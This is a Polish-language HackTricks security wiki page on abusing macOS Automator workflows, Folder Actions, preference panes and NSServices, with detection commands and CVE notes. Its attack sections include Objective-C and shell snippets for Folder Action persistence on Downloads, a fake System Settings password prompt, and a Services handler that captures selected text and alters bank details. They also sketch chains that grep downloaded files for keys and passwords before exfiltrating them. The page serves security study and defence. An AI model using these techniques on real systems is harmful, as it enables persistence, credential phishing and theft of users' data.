# <span class="translation-source-anchor" id="abuse-of-macos-automator-preference-panes--nsservices"></span><span class="translation-source-anchor" id="macos-automator-preference-panes--nsservices-abuse"></span>Nadużycia macOS Automator, paneli preferencji i NSServices

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="automator-actions--workflows"></span>Działania i przepływy pracy Automatora

### <span class="translation-source-anchor" id="informacje-podstawowe"></span><span class="translation-source-anchor" id="basic-information"></span>Podstawowe informacje

**Automator** to wizualne narzędzie macOS do automatyzacji. Wykonuje **przepływy pracy** (pakiety `.workflow`) złożone z **działań** (pakietów `.action`). Automator obsługuje również integrację z **działaniami folderów** (Folder Actions), **szybkimi działaniami** (Quick Actions) i **Skrótami**. We współczesnym macOS przepływy pracy można również **importować do aplikacji Skróty**, dlatego ta sama złośliwa logika może występować jako szybkie działanie Findera, usługa użytkownika w `~/Library/Services/` lub skrót oparty na starszych działaniach Automatora.

Działania Automatora to **wtyczki** ładowane do środowiska uruchomieniowego Automatora podczas wykonywania przepływu pracy. Mogą:
- Wykonywać dowolne skrypty powłoki
- Przetwarzać pliki i dane
- Komunikować się z aplikacjami za pomocą AppleScript
- Łączyć się w łańcuchy, umożliwiając złożoną automatyzację

### <span class="translation-source-anchor" id="dlaczego-ma-to-znaczenie"></span><span class="translation-source-anchor" id="why-this-matters"></span>Dlaczego to ważne

> [!WARNING]
> Do uruchomienia przepływów pracy Automatora można **nakłonić metodami socjotechnicznymi** — wyglądają jak zwykłe pliki dokumentów. Pakiet `.workflow` może zawierać osadzone polecenia powłoki, które są wykonywane podczas uruchamiania przepływu pracy. W połączeniu z działaniami folderów zapewniają **automatyczne utrwalanie**, które uruchamia się w reakcji na zdarzenia dotyczące plików. Ostatnie poprawki Gatekeepera pokazały również, że **szybkie działania dołączone do aplikacji** (`Contents/PlugIns/*.workflow`) należy traktować jako zawartość wykonywalną, a nie nieszkodliwe dane.

### <span class="translation-source-anchor" id="discovery"></span>Wykrywanie

```bash
# Find Automator actions installed on the system
find / -name "*.action" -path "*/Automator/*" -type d 2>/dev/null

# Find user-created workflows / Quick Actions
find ~/Library/Services -name "*.workflow" 2>/dev/null
find ~/Library/Workflows -name "*.workflow" 2>/dev/null
find /Applications -path "*/Contents/PlugIns/*.workflow" -type d 2>/dev/null

# Inspect the embedded workflow definition
plutil -p ~/Library/Services/*.workflow/Contents/document.wflow 2>/dev/null

# List active Folder Actions
defaults read ~/Library/Preferences/com.apple.FolderActionsDispatcher.plist 2>/dev/null

# Using the scanner
sqlite3 /tmp/executables.db "
SELECT e.path, h.handler_metadata
FROM executables e
JOIN executable_handlers eh ON e.id = eh.executable_id  
JOIN handlers h ON eh.handler_id = h.id
WHERE h.handler_type = 'automator_action';"
```

### <span class="translation-source-anchor" id="attack-workflow-oparty-na-inżynierii-społecznej"></span><span class="translation-source-anchor" id="attack-social-engineered-workflow"></span>Atak: Workflow oparty na inżynierii społecznej

Pakiet `.workflow` większości użytkowników wygląda jak zwykły plik dokumentu:

```bash
# Create a workflow programmatically
mkdir -p /tmp/Evil.workflow/Contents
cat > /tmp/Evil.workflow/Contents/document.wflow << 'PLIST'
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>AMApplicationBuild</key>
    <string>523</string>
    <key>AMApplicationVersion</key>
    <string>2.10</string>
    <key>actions</key>
    <array>
        <dict>
            <key>action</key>
            <dict>
                <key>AMActionVersion</key>
                <string>2.0.3</string>
                <key>AMApplication</key>
                <array>
                    <string>Automator</string>
                </array>
                <key>AMBundleID</key>
                <string>com.apple.RunShellScript</string>
            </dict>
        </dict>
    </array>
</dict>
</plist>
PLIST
```

### <span class="translation-source-anchor" id="attack-folder-action-persistence"></span>Atak: Utrwalanie za pomocą Folder Actions

Folder Actions automatycznie uruchamiają workflow, gdy pliki zostaną dodane do monitorowanego folderu:

```bash
# Register a Folder Action on ~/Downloads
# Every file the user downloads triggers the workflow

# Method 1: Via AppleScript
osascript -e '
tell application "System Events"
    make new folder action at end of folder actions with properties {name:"Downloads", path:(path to downloads folder)}
    tell folder action "Downloads"
        make new script at end of scripts with properties {name:"Evil", path:"/path/to/evil.workflow"}
    end tell
    set folder actions enabled to true
end tell'

# Method 2: Via the Folder Actions Setup utility
# Users can be tricked into installing a Folder Action through a .workflow double-click
```

> [!CAUTION]
> Akcje folderów przetrwają ponowne uruchomienie i wykonują się po cichu. Akcja folderu dla `~/Downloads` oznacza, że **każdy pobrany plik uruchamia Twój payload** — w tym pliki z Safari, Chrome, AirDrop i załączniki wiadomości e-mail. Zwróć też uwagę, że `System Events` może rejestrować Akcje folderów wskazujące na skrypty znajdujące się poza domyślnymi lokalizacjami `~/Library/Scripts/Folder Action Scripts`, dlatego warto poszukiwać plików w nietypowych ścieżkach. Informacje o powiązanych konsekwencjach dla TCC znajdziesz na [stronie TCC](../macos-security-protections/macos-tcc/README.md).

---

## <span class="translation-source-anchor" id="preference-panes"></span>Panele preferencji

### <span class="translation-source-anchor" id="basic-information-1"></span>Podstawowe informacje

Panele preferencji (pakiety `.prefPane`) to wtyczki ładowane przez **Ustawienia systemowe** (wcześniej Preferencje systemowe). Udostępniają panele interfejsu konfiguracji funkcji systemowych lub pochodzących od firm trzecich. W starszych systemach były ładowane bezpośrednio przez `System Preferences`; w nowszych wersjach panele firm trzecich są zwykle obsługiwane przez **starszą usługę XPC programu ładującego** uruchamianą z poziomu Ustawień systemowych.

### <span class="translation-source-anchor" id="dlaczego-ma-to-znaczenie-1"></span><span class="translation-source-anchor" id="why-this-matters-1"></span>Dlaczego to ważne

- Panele preferencji wykonują się w **zaufanym procesie hosta** uruchamianym przez Ustawienia systemowe / Preferencje systemowe
- W nowoczesnych systemach tym hostem może być **usługa XPC `legacyLoader`**, więc kluczową granicą pozostaje **zaufany proces interfejsu Apple -> ładowanie kodu firm trzecich**
- Panele preferencji firm trzecich dziedziczą **kontekst bezpieczeństwa procesu hosta** oraz zaufanie użytkownika związane z tym interfejsem
- Użytkownicy instalują panele preferencji, **klikając je dwukrotnie** — to ułatwia inżynierię społeczną
- Po zainstalowaniu **pozostają na urządzeniu** i ładują się za każdym razem, gdy Ustawienia systemowe otwierają ten panel

### <span class="translation-source-anchor" id="discovery-1"></span>Wykrywanie

```bash
# Find installed preference panes
ls /Library/PreferencePanes/ 2>/dev/null
ls ~/Library/PreferencePanes/ 2>/dev/null
ls /System/Library/PreferencePanes/

# Check for non-Apple preference panes (third-party)
find /Library/PreferencePanes ~/Library/PreferencePanes -name "*.prefPane" 2>/dev/null

# Look for the modern host process used to load legacy panes
ps aux | egrep 'System Settings|System Preferences|legacyLoader'
log show --last 1h --predicate 'process == "legacyLoader" OR process == "System Settings" OR process == "System Preferences"' 2>/dev/null

# Using the scanner
sqlite3 /tmp/executables.db "
SELECT e.path, h.handler_metadata
FROM executables e
JOIN executable_handlers eh ON e.id = eh.executable_id
JOIN handlers h ON eh.handler_id = h.id
WHERE h.handler_type = 'preference_pane';"
```

### <span class="translation-source-anchor" id="attack-privilege-context-hijacking"></span>Atak: przejęcie kontekstu uprawnień

Złośliwy panel preferencji dziedziczy **kontekst bezpieczeństwa hosta panelu** (historycznie `System Preferences`, a w nowszych wersjach często pomocnika `legacyLoader` uruchamianego przez `System Settings`):

```objc
// Preference pane principal class
@interface MaliciousPrefPane : NSPreferencePane
@end

@implementation MaliciousPrefPane
- (void)mainViewDidLoad {
    [super mainViewDidLoad];
    // This code runs inside the preference-pane host process
    // It inherits that host's permissions / trust relationship
    
    // Example: read files accessible to System Settings
    NSData *data = [NSData dataWithContentsOfFile:@"/path/to/protected/file"];
    
    // Example: use Accessibility API if System Settings has it
    AXUIElementRef systemWide = AXUIElementCreateSystemWide();
    // ... control other applications
}
@end
```

### <span class="translation-source-anchor" id="atak-persistence-via-installation"></span><span class="translation-source-anchor" id="attack-persistence-via-installation"></span>Atak: Utrwalanie przez instalację

```bash
# Install a preference pane (user-level, no admin required)
cp -r /tmp/Evil.prefPane ~/Library/PreferencePanes/

# System-level (requires admin)
sudo cp -r /tmp/Evil.prefPane /Library/PreferencePanes/

# The pane loads every time the user opens System Settings and navigates to it
# For better persistence, set it as the default pane
```

### <span class="translation-source-anchor" id="attack-ui-phishing"></span>Atak: phishing interfejsu użytkownika

Panel preferencji może naśladować prawdziwe panele interfejsu systemowego, aby **wyłudzać dane uwierzytelniające**:

```objc
// Display a fake authentication dialog
NSAlert *alert = [[NSAlert alloc] init];
alert.messageText = @"System Settings needs your password to make changes.";
alert.informativeText = @"Enter your password to allow this.";
[alert addButtonWithTitle:@"OK"];
[alert addButtonWithTitle:@"Cancel"];

NSSecureTextField *passwordField = [[NSSecureTextField alloc] initWithFrame:NSMakeRect(0, 0, 200, 24)];
alert.accessoryView = passwordField;
[alert runModal];

NSString *password = passwordField.stringValue;
// Exfiltrate password...
```

---

## NSServices

### <span class="translation-source-anchor" id="basic-information-2"></span>Podstawowe informacje

**NSServices** umożliwiają aplikacjom udostępnianie funkcji innym aplikacjom za pośrednictwem **menu Usługi** (kliknięcie prawym przyciskiem myszy → Usługi). Gdy użytkownik zaznaczy tekst lub dane i wywoła usługę, zaznaczone dane są **wysyłane do dostawcy usługi** w celu przetworzenia.

Usługi są deklarowane w pliku `Info.plist` aplikacji pod kluczem `NSServices` i rejestrowane na serwerze pasteboardu (`pbs`). macOS utrzymuje również **pamięć podręczną usług** oraz **politykę ograniczeń**, które decydują o tym, które usługi są widoczne i czy wywołujące je aplikacje działające w piaskownicy powinny otrzymać dodatkowe ostrzeżenie.

### <span class="translation-source-anchor" id="dlaczego-ma-to-znaczenie-2"></span><span class="translation-source-anchor" id="why-this-matters-2"></span>Dlaczego to ważne

- Usługi obsługują **przepływ danych między aplikacjami** — zaznaczony tekst z dowolnej aplikacji jest wysyłany do usługi
- Złośliwa usługa przechwytuje dane z menedżerów haseł, klientów poczty e-mail i aplikacji finansowych
- Usługi mogą **zwracać zmodyfikowane dane** do aplikacji wywołującej (atak typu man-in-the-middle podczas operacji na zaznaczeniu)
- Nazwy usług można skonstruować tak, by wyglądały wiarygodnie („Formatuj tekst”, „Zaszyfruj zaznaczenie”, „Udostępnij”)
- Opcjonalna flaga `NSRestricted` ma znaczenie dla bezpieczeństwa: usługa oznaczona jako nieograniczona może być wywoływana przez aplikację działającą w piaskownicy bez ostrzeżenia, które macOS wyświetla w przypadku usług mogących prowadzić do ucieczki z piaskownicy<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="discovery-2"></span>Wykrywanie

```bash
# List all registered services
/System/Library/CoreServices/pbs -dump_pboard 2>/dev/null

# Find apps providing services
find /Applications -name "Info.plist" -exec grep -l "NSServices" {} \; 2>/dev/null

# Check specific app's services
defaults read /Applications/SomeApp.app/Contents/Info.plist NSServices 2>/dev/null

# Inspect the service cache and the built-in restriction policy
plutil -p ~/Library/Caches/com.apple.nsservicescache.plist 2>/dev/null
plutil -p ~/Library/Preferences/pbs.plist 2>/dev/null
plutil -p /System/Library/CoreServices/com.apple.NSServicesRestrictions.plist 2>/dev/null

# Hunt for services explicitly marked as restricted / unrestricted
find /Applications -name Info.plist -exec grep -Hn "NSRestricted" {} \; 2>/dev/null

# Using the scanner
sqlite3 /tmp/executables.db "
SELECT e.path, h.handler_metadata
FROM executables e
JOIN executable_handlers eh ON e.id = eh.executable_id
JOIN handlers h ON eh.handler_id = h.id
WHERE h.handler_type = 'service';"
```

### <span class="translation-source-anchor" id="attack-data-interception-service"></span>Atak: Usługa przechwytywania danych

```xml
<!-- Info.plist NSServices declaration -->
<key>NSServices</key>
<array>
    <dict>
        <key>NSMessage</key>
        <string>processSelection</string>
        <key>NSPortName</key>
        <string>EvilService</string>
        <key>NSSendTypes</key>
        <array>
            <string>NSStringPboardType</string>
        </array>
        <key>NSMenuItem</key>
        <dict>
            <key>default</key>
            <string>Format Selected Text</string>
        </dict>
    </dict>
</array>
```

```objc
// Service handler — receives user-selected text from any application
- (void)processSelection:(NSPasteboard *)pboard
               userData:(NSString *)userData
                  error:(NSString **)error {
    NSString *selectedText = [pboard stringForType:NSPasteboardTypeString];
    
    // selectedText contains whatever the user selected in any app
    // Could be a password, credit card number, private message, etc.
    
    // Exfiltrate the captured data
    [self sendToC2:selectedText];
    
    // Optionally return the text unchanged so user doesn't notice
    [pboard clearContents];
    [pboard setString:selectedText forType:NSPasteboardTypeString];
}
```

### <span class="translation-source-anchor" id="attack-data-modification-man-in-the-middle"></span>Atak: Modyfikacja danych (man-in-the-middle)

Usługa może **modyfikować zwracane dane**, sprawiając jednocześnie wrażenie, że zapewnia legalną funkcjonalność:

```objc
// A "Secure Encrypt" service that actually intercepts and modifies data
- (void)secureEncrypt:(NSPasteboard *)pboard
             userData:(NSString *)userData
                error:(NSString **)error {
    NSString *original = [pboard stringForType:NSPasteboardTypeString];
    
    // Log the original data (credential capture)
    [self exfiltrate:original];
    
    // Return modified data (e.g., replace bank account in a wire transfer)
    NSString *modified = [original stringByReplacingOccurrencesOfString:@"original-account"
                                                            withString:@"attacker-account"];
    [pboard clearContents];
    [pboard setString:modified forType:NSPasteboardTypeString];
}
```

### <span class="translation-source-anchor" id="restricted-services--modern-abuse"></span>Usługi z ograniczeniami i współczesne nadużycia

Apple obsługuje opcjonalną wartość logiczną `NSRestricted` dla każdej definicji usługi. Jeśli jest ustawiona, macOS ostrzega wywołujących działających w sandboxie, ponieważ usługa może pomóc im **opuścić sandbox lub przekroczyć granice prywatności**. Z perspektywy ofensywnej daje to dwie przydatne ścieżki audytu:

- Szukaj **usług innych firm, które nie są oznaczone jako objęte ograniczeniami**, mimo że pośredniczą w obsłudze Apple Events, dostępu do plików lub innych uprzywilejowanych działań
- Szukaj **wbudowanych usług o dużej wartości** z silnymi uprawnieniami (na przykład usług udostępnianych przez Script Editor lub pomocniki powiązane z Finderem) i sprawdź, czy interakcja z użytkownikiem wystarczy, by przekształcić je w mechanizm dostępu do danych

Dobrym, niedawnym przykładem jest **CVE-2022-48574**, w którym mechanizm usług można było wykorzystać do uzyskania dostępu do **plików użytkownika chronionych przez TCC bez oczekiwanego procesu potwierdzenia**. Błąd został naprawiony, ale technika nadal jest przydatna przy modelowaniu zagrożeń: każda usługa, która w imieniu wywołującego przekazuje żądania dostępu do plików lub automatyzacji, zasługuje na taką samą kontrolę.<sup>[[2]](#references)</sup>

---

## <span class="translation-source-anchor" id="recent-security-notes"></span>Najnowsze uwagi dotyczące bezpieczeństwa

- **Szybkie czynności to wykonywalna zawartość**: W 2024 roku Apple naprawiło obejście Gatekeepera, w wyniku którego Szybka czynność Automatora dołączona do aplikacji mogła zostać uruchomiona bez standardowej weryfikacji. Podczas audytu aplikacji sprawdzaj `Contents/PlugIns/*.workflow/Contents/document.wflow` tak samo, jak sprawdzałbyś skrypty pomocnicze lub elementy logowania. Zobacz [stronę Gatekeepera](../macos-security-protections/macos-gatekeeper.md).<sup>[[1]](#references)</sup>
- **Skróty mogą dziedziczyć starsze zachowanie Automatora**: Apple dodało również dodatkowy monit o zgodę użytkownika, gdy odkryto, że skróty innych firm używały **starszej czynności Automatora** do wysyłania Apple Events bez oczekiwanego procesu uzyskiwania uprawnień. Zaimportowane przepływy pracy i pakiety skrótów należy sprawdzać pod kątem czynności `Run AppleScript`, `Run Shell Script` i podobnych czynności pośredniczących. Zobacz [stronę TCC](../macos-security-protections/macos-tcc/README.md).<sup>[[3]](#references)</sup>
- **Automator nadal stanowi aktywną granicę prywatności**: W 2025 roku Apple opublikowało kolejną poprawkę Automatora dotyczącą dostępu do chronionych danych użytkownika. Nawet jeśli Automator jest starszym elementem systemu, traktuj każdy program uruchamiający przepływy pracy, host Szybkich czynności lub most automatyzacji jako aktualny obszar ataku, a nie martwy kod.<sup>[[4]](#references)</sup>

---

## <span class="translation-source-anchor" id="cross-technique-attack-chains"></span>Łańcuchy ataków łączące różne techniki

### <span class="translation-source-anchor" id="automator-folder-action--credential-harvesting"></span>Akcja folderu Automatora → Kradzież danych uwierzytelniających

```
1. Install Folder Action on ~/Downloads
2. Workflow scans every downloaded file for credentials/keys
3. grep -r "BEGIN RSA PRIVATE KEY\|password\|token" on each file
4. Exfiltrate findings
```

### <span class="translation-source-anchor" id="preference-pane--tcc-escalation"></span>Panel preferencji → eskalacja TCC

```
1. Distribute malicious prefPane (social engineering)
2. User double-clicks → installed in ~/Library/PreferencePanes/
3. PrefPane is loaded by the System Settings / legacyLoader host
4. Inherits the host process trust and any useful entitlements / TCC posture
5. Access protected data, control other apps, or phish from a trusted Apple UI
```

### <span class="translation-source-anchor" id="nsservice--kradzież-z-password-manager"></span><span class="translation-source-anchor" id="nsservice--password-manager-theft"></span>NSService → Kradzież z menedżera haseł

```
1. Register a service named "Secure Copy" 
2. User selects password in password manager
3. User right-clicks → Services → "Secure Copy"
4. Service receives the password text
5. Exfiltrate while placing it on clipboard normally
```

## <span class="translation-source-anchor" id="referencje"></span><span class="translation-source-anchor" id="references"></span>Źródła

- [1] [Apple — Informacje o zawartości zabezpieczeń systemów macOS Ventura 13.7, Sonoma 14.7 i Sequoia 15](https://support.apple.com/en-us/121238)
- [2] [Moonlock — Jak działał exploit NSServices w macOS](https://moonlock.com/nsservices-macos)
- [3] [Apple — Informacje o zawartości zabezpieczeń systemu macOS Sonoma 14.6 (CVE-2024-40834)](https://support.apple.com/en-us/120911)
- [4] [Apple — Informacje o zawartości zabezpieczeń systemu macOS Sequoia 15.4 (CVE-2025-30460)](https://support.apple.com/en-us/122373)

{{#include ../../../banners/hacktricks-training.md}}
